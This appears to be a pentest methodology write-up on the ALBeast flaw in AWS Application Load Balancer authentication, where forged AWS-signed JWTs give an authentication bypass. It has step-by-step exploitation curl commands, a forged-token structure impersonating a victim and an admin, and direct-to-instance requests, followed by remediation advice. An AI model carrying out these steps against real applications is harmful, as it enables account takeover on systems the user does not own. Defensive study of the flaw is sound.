# AWS ALB Authentication Bypass via Shared Regional JWK Server (ALBeast)

## Overview

AWS Application Load Balancer (ALB) authentication uses shared regional JWK server (`https://public-keys.auth.elb.<region>.amazonaws.com/<kid>`) to distribute public keys for JWT verification. Because any ALB in region uses same key server, attacker who creates their own ALB in same region can mint legitimately AWS-signed JWTs with arbitrary identity claims. If target application is directly reachable (bypassing its ALB) and does not validate `signer` field in JWT header, forged token grants full authentication bypass. Attacker can additionally forge `issuer` field via session/configuration desync. Over 15,000 applications were identified as potentially affected.

## Indicators of Vulnerability

- Response headers contain `Server: awselb` or `x-amzn-*` values indicating ALB fronting
- application is reachable at direct IP or hostname that does not return ALB authentication redirects
- JWT header contains `signer` field that references ALB ARN, but application does not validate it
- Login flow redirects through `/oauth2/idpresponse` — ALB OIDC callback path
- `x-amzn-oidc-data` header is accepted directly by application without ALB interception
- issuer (`iss`) is widely shared IdP (e.g., `https://accounts.google.com`) used by many organizations

## Exploitation Methodology

### Step 1: Confirm ALB authentication is in use

```bash
# Check for ALB-specific response headers
curl -sI https://target.example.com/ | grep -i "server: awselb\|x-amzn"

# Check for the ALB OIDC callback path — presence confirms ALB auth is configured
curl -sI https://target.example.com/ | grep -i "oauth2/idpresponse"
```

### Step 2: Discover whether application is directly accessible

ALB strips `x-amzn-oidc-data` from incoming requests — attack only works if application instance is reachable without going through ALB.

```bash
# Enumerate the application's direct IP by checking TLS certificate SANs,
# DNS history, cloud metadata, or HTTP headers that leak internal addresses.

# AWS publishes all IP ranges — filter to the correct region:
curl -s https://ip-ranges.amazonaws.com/ip-ranges.json | jq '.prefixes[] | select(.service=="EC2" and .region=="us-east-1")'

# Send a request directly to the discovered IP with the x-amzn-oidc-data header:
curl -H "x-amzn-oidc-data: <TEST_JWT>" https://<direct-ip>/ \
  --header "Host: target.example.com"
# If the application processes the header rather than returning an ALB redirect,
# direct access is confirmed.
```

### Step 3: Create attacker-controlled ALB in same region

Provision ALB in same AWS region as target. Configure it with your own OIDC IdP (any valid OIDC provider). This ALB will sign JWTs using AWS-managed key that is published to shared regional JWK server.

### Step 4: Mint forged JWT with arbitrary identity claims

Authenticate through your own ALB with identity claims you want to assert (e.g., target user's email). Resulting `x-amzn-oidc-data` JWT is signed by AWS but contains attacker-controlled claims.

```
JWT header structure produced by ALB:
{
  "alg": "ES256",
  "kid": "<your-alb-key-id>",            // Points to your key on the shared regional server
  "signer": "<your-alb-arn>",            // Identifies your ALB — NOT the target's
  "iss": "<your-idp-issuer>",
  "client": "<your-alb-client-id>",
  "exp": <timestamp>
}
```

### Step 5: Forge issuer field (if target validates `iss`)

If application validates issuer claim:

1. Authenticate through your ALB → receive `AWSELBAuthSessionCookie`
2. Update your ALB configuration: change OIDC IdP issuer URL to match target's IdP (e.g., `https://accounts.google.com`)
3. Wait for JWT TTL to expire (ALB tokens have 1-minute TTL)
4. ALB refreshes JWT using issuer from **current configuration** (not session)
5. Resulting JWT carries target's issuer, still signed by your ALB's key

```bash
# After changing ALB config, wait 60 seconds for JWT expiry, then capture the refreshed JWT.
# The new token has:
#   "iss": "https://accounts.google.com"   <- target's issuer
#   "signer": "<your-alb-arn>"             <- your ALB (most apps do not check this)
```

### Step 6: Send forged token directly to application

```bash
# Bypass the target's ALB entirely — send directly to the application instance
curl -H "x-amzn-oidc-data: <FORGED_JWT>" \
     -H "Host: target.example.com" \
     https://<direct-app-ip>/api/v1/resource

# The application fetches the public key from:
# https://public-keys.auth.elb.<region>.amazonaws.com/<kid>
# This returns your key — validation passes.
```

## Example Requests and Responses

**ALB-signed JWT (x-amzn-oidc-data) structure:**

```
Header (base64url-decoded):
{
  "alg": "ES256",
  "kid": "us-east-1-abcdef123456",        // Key ID on shared regional JWK server
  "signer": "arn:aws:elasticloadbalancing:us-east-1:ATTACKER_ACCT:loadbalancer/app/attacker-alb/xxxx",
  "iss": "https://accounts.google.com",   // Forged to match target's IdP
  "client": "attacker-client-id",
  "exp": 1720000000
}

Payload (base64url-decoded):
{
  "sub": "victim@target.example.com",     // Attacker-specified identity claim
  "email": "victim@target.example.com",
  "username": "victim"
}
```

**Public key fetch (performed by application during verification):**

```http
GET /us-east-1-abcdef123456 HTTP/1.1
Host: public-keys.auth.elb.us-east-1.amazonaws.com
# Returns the attacker's ALB public key — AWS-hosted, passes TLS validation
# Application trusts this key because it came from the official AWS endpoint
```

**Direct request to application bypassing ALB:**

```http
GET /api/v1/profile HTTP/1.1
Host: target.example.com
x-amzn-oidc-data: <FORGED_JWT>
x-amzn-oidc-accesstoken: <PLACEHOLDER>
x-amzn-oidc-identity: victim@target.example.com
# Application accepts x-amzn-oidc-data, verifies JWT against shared JWK server,
# receives attacker's key, validation passes → authenticated as victim
```

## Validation and Impact Demonstration

**CONFIRM:**
1. Create ALB in same region as target
2. Mint JWT via your ALB with test email address
3. Verify JWT validates against `https://public-keys.auth.elb.<region>.amazonaws.com/<your-kid>`
4. Send JWT directly to application; observe whether authentication succeeds

**EXPLOIT:**
1. Set identity claims to privileged account (admin email, admin group membership)
2. Deliver forged JWT directly to application
3. Observe full authentication bypass without knowing any credentials

**POC:**
```bash
# Confirm the key is accessible on the shared server:
curl https://public-keys.auth.elb.us-east-1.amazonaws.com/<your-alb-kid>

# Confirm the application validates against that endpoint:
# Capture application traffic and look for outbound requests to public-keys.auth.elb.*

# Submit forged JWT and capture authenticated response
curl -v \
  -H "x-amzn-oidc-data: <FORGED_JWT>" \
  -H "Host: target.example.com" \
  "https://<direct-ip>/api/v1/admin"
```

## Key Takeaways

- root cause is shared trust model: all ALBs in region publish keys to same endpoint, so any ALB's key is trusted by any application in that region that uses JWK server for verification. `signer` field exists precisely to distinguish between ALBs, but over 95% of examined implementations did not validate it.
- Two conditions must both be met for exploitation: (1) application is directly reachable without going through its ALB, and (2) application does not validate `signer` JWT field.
- ALB does not include `aud` (audience) claim in its tokens, removing standard defense that would otherwise differentiate intended recipients.
- Common OIDC issuers (Google, Okta, Cognito) are shared across thousands of organizations, making issuer-only validation insufficient — `signer` (ALB ARN) is only claim that uniquely identifies intended load balancer.
- Severity: **P1** (full authentication bypass) when both conditions are met. Remediation: validate `signer` field against expected ALB ARN, and restrict direct application access to only traffic originating from ALB security group.
